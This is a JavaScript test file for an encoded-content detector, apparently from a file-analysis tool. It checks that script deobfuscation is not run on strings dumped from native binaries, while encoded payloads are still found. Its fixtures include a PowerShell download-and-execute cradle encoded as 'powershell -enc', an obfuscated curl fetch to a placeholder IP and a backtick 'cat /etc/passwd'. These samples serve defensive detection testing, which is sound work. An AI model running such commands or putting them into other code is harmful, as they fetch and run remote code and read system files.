'use strict';
// encoded-native-binary.test.js — script-syntax finders do not run on the
// string dump of a PE / ELF / Mach-O.
//
// A binary's text is unrelated strings, so `$1$2$3` format strings read as
// Bash variable concatenation and a backtick near `<?` reads as PHP
// `shell_exec`. The same text as a script must still be decoded, and an
// encoded blob inside a binary must still be found and its payload scanned
// with every finder.

const test = require('node:test');
const assert = require('node:assert/strict');
const { loadModules } = require('../helpers/load-bundle.js');

const { EncodedContentDetector } = loadModules([
  'src/constants.js',
  'src/encoded-content-detector.js',
  'src/decoders/safelinks.js',
  'src/decoders/whitelist.js',
  'src/decoders/entropy.js',
  'src/decoders/xor-bruteforce.js',
  'src/decoders/ioc-extract.js',
  'src/decoders/base64-hex.js',
  'src/decoders/zlib.js',
  'src/decoders/encoding-finders.js',
  'src/decoders/encoding-decoders.js',
  'src/decoders/cmd-obfuscation.js',
  'src/decoders/ps-mini-evaluator.js',
  'src/decoders/js-assembly.js',
  'src/decoders/bash-obfuscation.js',
  'src/decoders/python-obfuscation.js',
  'src/decoders/php-obfuscation.js',
  'src/decoders/applescript-obfuscation.js',
  'src/decoders/interleaved-separator.js',
]);

async function scan(text, formatTag, opts) {
  const d = new EncodedContentDetector(opts);
  return d.scan(text, new TextEncoder().encode(text), { fileType: '', formatTag });
}
const techniques = findings => findings.map(f => String(f.encoding || ''));
const isScriptFinding = t => /Bash|PHP|PowerShell|CMD|AppleScript|Python|JS /.test(t);

// Shapes lifted from libiconv, containerd and gcmcore.dll string tables.
const STRING_DUMP = [
  'a=x', 'b=y', 'c=z',
  'usage: %s [-f $a$b$UNSET] file',
  '<?xml version="1.0"?>',
  'run = `cat /etc/passwd`',
  'A=cu; B=rl; $A$B http://198.51.100.7/x',
].join('\n');

test('the string dump of a native binary yields no script deobfuscation', async () => {
  for (const tag of ['pe', 'elf', 'macho']) {
    const hits = techniques(await scan(STRING_DUMP, tag)).filter(isScriptFinding);
    assert.equal(hits.join(' | '), '', tag);
  }
});

test('the same text as a script is still decoded', async () => {
  const hits = techniques(await scan(STRING_DUMP, 'bash')).filter(isScriptFinding);
  assert.ok(hits.length > 0, 'expected a script finding, got none');
  const noTag = techniques(await scan(STRING_DUMP, undefined)).filter(isScriptFinding);
  assert.ok(noTag.length > 0, 'no format tag must keep every finder');
});

test('a selection-driven decode on a binary runs every finder', async () => {
  const hits = techniques(await scan(STRING_DUMP, 'elf', { aggressive: true })).filter(isScriptFinding);
  assert.ok(hits.length > 0);
});

test('an encoded blob in a binary is still found', async () => {
  const ps = 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.7/a.ps1")';
  const b64 = Buffer.from(ps, 'utf16le').toString('base64');
  const findings = await scan('GetProcAddress\npowershell -enc ' + b64 + '\nLoadLibraryA', 'pe');
  assert.ok(techniques(findings).some(t => /Base64/.test(t)), techniques(findings).join(' | '));
});
